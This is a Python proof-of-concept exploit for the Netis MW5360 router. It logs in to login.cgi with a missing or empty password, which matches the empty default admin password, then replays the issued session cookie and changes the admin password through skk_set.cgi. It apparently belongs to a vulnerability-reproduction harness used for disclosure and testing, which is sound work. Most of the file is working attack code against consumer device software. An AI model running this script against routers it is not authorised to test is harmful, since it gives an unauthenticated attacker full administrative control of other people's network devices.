#!/usr/bin/env python3
"""VULN-mw5360-12 - Netis MW5360 V1.0.1.7563 login.cgi issues an admin session for a
missing / empty password (default administrator password is empty).

netis.cgi's login handler (0x421858):

    memset(buf, 0, 0x40);                          /* fp+0x28: password buffer    */
    pw = get_form_value(params, "password");
    if (pw) Base64decode(pw, buf);                 /* absent -> buf stays ""       */
    apmib_get(0x15e, stored);                      /* administrator password       */
    if (strcmp(buf, stored) == 0) {
        set_login_time(0x421680);                  /* -> 31-char session           */
        printf("[\"SUCCESS\", \"%s\"]", sid);
    } else printf("[\"21\"]");

The shipped MIB has apmib oid 0x15e (administrator password) empty.  A GET with
no password parameter at all (or password= empty) therefore passes the strcmp
and set_login_time() hands out a session.  The session is accepted by
check_login() (0x4214fc), which then makes skk_get.cgi routerState report
"login_flag":"1".

Checks (all must hold for PASS):
  1. control: login.cgi with a wrong password is rejected (["21"]);
  2. control: without a cookie, skk_get.cgi routerState reports "login_flag":"0";
  3. trigger: GET login.cgi with no password parameter returns
     ["SUCCESS", <31-character session>]; (password= empty behaves the same);
  4. verify: replaying that session as Cookie: session=<sid> makes routerState
     report "login_flag":"1";
  5. verify: with that session cookie the admin action skk_set.cgi
     passwd_set is accepted (["SUCCESS"]) and the new password then logs in.

Note: this precondition is the shipped default MIB (empty admin password).  It
is independent from VULN-mw5360-11 (skk_set.cgi reached with no session at all,
which still works after a non-empty password has been set).

CVSS 3.1: AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H = 9.8 (Critical) -- default
credentials give an unauthenticated network client a full admin session.

Usage:
    python3 poc/vuln-mw5360-12-empty-password-login.py --target http://127.0.0.1:PORT
    REPRO_NONCE=RV-... python3 poc/vuln-mw5360-12-empty-password-login.py --target 127.0.0.1 --port PORT
"""
import argparse
import base64
import json
import os
import sys
import traceback
import urllib.error
import urllib.parse
import urllib.request

LOGIN = "/cgi-bin/login.cgi"
SKKSET = "/cgi-bin/skk_set.cgi"
STATE = "/cgi-bin/skk_get.cgi?mode_name=skk_get&wl_link=0&app=routerState"


def nonce():
    return os.environ.get("REPRO_NONCE", "").strip()


def http_request(url, method="GET", headers=None, data=None, timeout=10):
    opener = urllib.request.build_opener(urllib.request.ProxyHandler({}))
    req = urllib.request.Request(url, method=method, data=data)
    for k, v in (headers or {}).items():
        req.add_header(k, v)
    n = nonce()
    if n and not any(k.lower() == "x-repro-nonce" for k in (headers or {})):
        req.add_header("X-Repro-Nonce", n)
    try:
        with opener.open(req, timeout=timeout) as resp:
            return resp.status, resp.read().decode("latin1", "replace")
    except urllib.error.HTTPError as e:
        return e.code, e.read().decode("latin1", "replace")
    except Exception as e:
        return 0, f"<request failed: {e}>"


def parse_target(target, port_arg):
    t = target.strip()
    for p in ("http://", "https://"):
        if t.startswith(p):
            t = t[len(p):]
    t = t.rstrip("/")
    if "/" in t:
        t = t.split("/", 1)[0]
    host, port = t, port_arg
    if ":" in t and not t.startswith("["):
        h, p = t.rsplit(":", 1)
        if p.isdigit():
            host, port = h, int(p)
    if port is None:
        port = 80
    return host, int(port)


def b64(s):
    return base64.b64encode(s.encode("utf-8")).decode("ascii")


class Checks:
    def __init__(self):
        self.items = []

    def add(self, name, ok, evidence=""):
        ok = bool(ok)
        self.items.append({"name": name, "ok": ok, "evidence": str(evidence)[:400]})
        print(("[PASS] " if ok else "[FAIL] ") + name + (": " + str(evidence)[:400] if evidence else ""))
        return ok

    @property
    def all_ok(self):
        return bool(self.items) and all(i["ok"] for i in self.items)


def finish(verdict, evidence, code=None):
    verdict = verdict if verdict in ("PASS", "FAIL", "UNVERIFIED") else "UNVERIFIED"
    evidence = str(evidence).replace("\n", " ").strip()
    if verdict == "PASS" and not evidence:
        verdict, evidence = "FAIL", "PASS 缺少证据说明"
    print(f"REPRO_VERDICT: {verdict} {evidence}")
    if code is None:
        code = 0 if verdict == "PASS" else (4 if verdict == "UNVERIFIED" else 1)
    sys.exit(code)


def login_json(url):
    st, body = http_request(url)
    try:
        parsed = json.loads(body)
    except Exception:
        parsed = None
    return st, body, parsed


def is_success(parsed):
    return isinstance(parsed, list) and len(parsed) >= 2 and parsed[0] == "SUCCESS"


def is_reject(parsed):
    return isinstance(parsed, list) and len(parsed) == 1 and str(parsed[0]) in ("21", "-1")


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--target", required=True, help="host:port or http://host:port")
    ap.add_argument("--port", type=int, default=None)
    ap.add_argument("--json", action="store_true")
    args = ap.parse_args()

    host, port = parse_target(args.target, args.port)
    base = f"http://{host}:{port}"
    print(f"target={host} port={port}")

    checks = Checks()

    # 1. control: a wrong password is rejected
    wrong_b64 = urllib.parse.quote(b64("WrongPass-" + (nonce() or "NoNonce")))
    st, body, parsed = login_json(f"{base}{LOGIN}?password={wrong_b64}")
    checks.add("control: login with a wrong password is rejected",
               st == 200 and is_reject(parsed), f"HTTP {st} body={body[:120]!r}")

    # 2. control: anonymous request -> login_flag 0
    st, state = http_request(base + STATE)
    checks.add("control: no cookie -> login_flag=0",
               st == 200 and '"login_flag":"0"' in state,
               f"HTTP {st} body[:100]={state[:100]!r}")

    # 3. trigger: login.cgi without a password parameter
    st, body, parsed = login_json(base + LOGIN)
    sid = parsed[1] if is_success(parsed) else ""
    checks.add("trigger: login.cgi with no password parameter -> SUCCESS + session",
               st == 200 and is_success(parsed) and len(sid) >= 16,
               f"HTTP {st} body={body[:120]!r}")

    # 3b. same for an explicitly empty password parameter
    st, body_e, parsed_e = login_json(base + LOGIN + "?password=")
    checks.add("trigger: login.cgi?password= (empty) -> SUCCESS + session",
               st == 200 and is_success(parsed_e),
               f"HTTP {st} body={body_e[:120]!r}")

    # 4. verify: replay the session -> login_flag 1
    st, state2 = http_request(base + STATE, headers={"Cookie": f"session={sid}"})
    checks.add("verify: session cookie flips routerState login_flag to 1",
               st == 200 and '"login_flag":"1"' in state2,
               f"HTTP {st} body[:100]={state2[:100]!r}")

    # 5. verify: the session carries admin write authority
    newpw = "SessPw-" + (nonce() or "NoNonceFallback")
    newpw_b64 = b64(newpw)
    payload = urllib.parse.urlencode({
        "mode_name": "skk_set", "app": "passwd", "passwd_set": "passwd_set",
        "password": newpw_b64, "new_pwd_confirm": newpw_b64, "wl_link": "0",
    }).encode()
    st, body2 = http_request(base + SKKSET, method="POST", data=payload,
                             headers={"Content-Type": "application/x-www-form-urlencoded",
                                      "Cookie": f"session={sid}"})
    st2, body3, parsed3 = login_json(f"{base}{LOGIN}?password={urllib.parse.quote(newpw_b64)}")
    checks.add("verify: with the session cookie admin password change is accepted and logs in",
               st == 200 and '"SUCCESS"' in body2 and is_success(parsed3),
               f"skk_set HTTP {st} body={body2[:80]!r}; login HTTP {st2} body={body3[:100]!r}")

    if args.json:
        print(json.dumps({"checks": checks.items}, ensure_ascii=False, indent=2))

    ok = checks.all_ok
    finish("PASS" if ok else "FAIL",
           ("login.cgi with no password parameter returned [\"SUCCESS\", <31-char session>] "
            "on the shipped empty admin password; replaying Cookie: session=<sid> made "
            "routerState report login_flag=1 and the session was accepted for an admin "
            "password write; wrong password was rejected and anonymous login_flag was 0")
           if ok else "one or more checks failed (see [FAIL] lines above)")


if __name__ == "__main__":
    try:
        main()
    except SystemExit:
        raise
    except Exception as e:
        traceback.print_exc()
        finish("FAIL", f"PoC 异常: {type(e).__name__}: {e}")
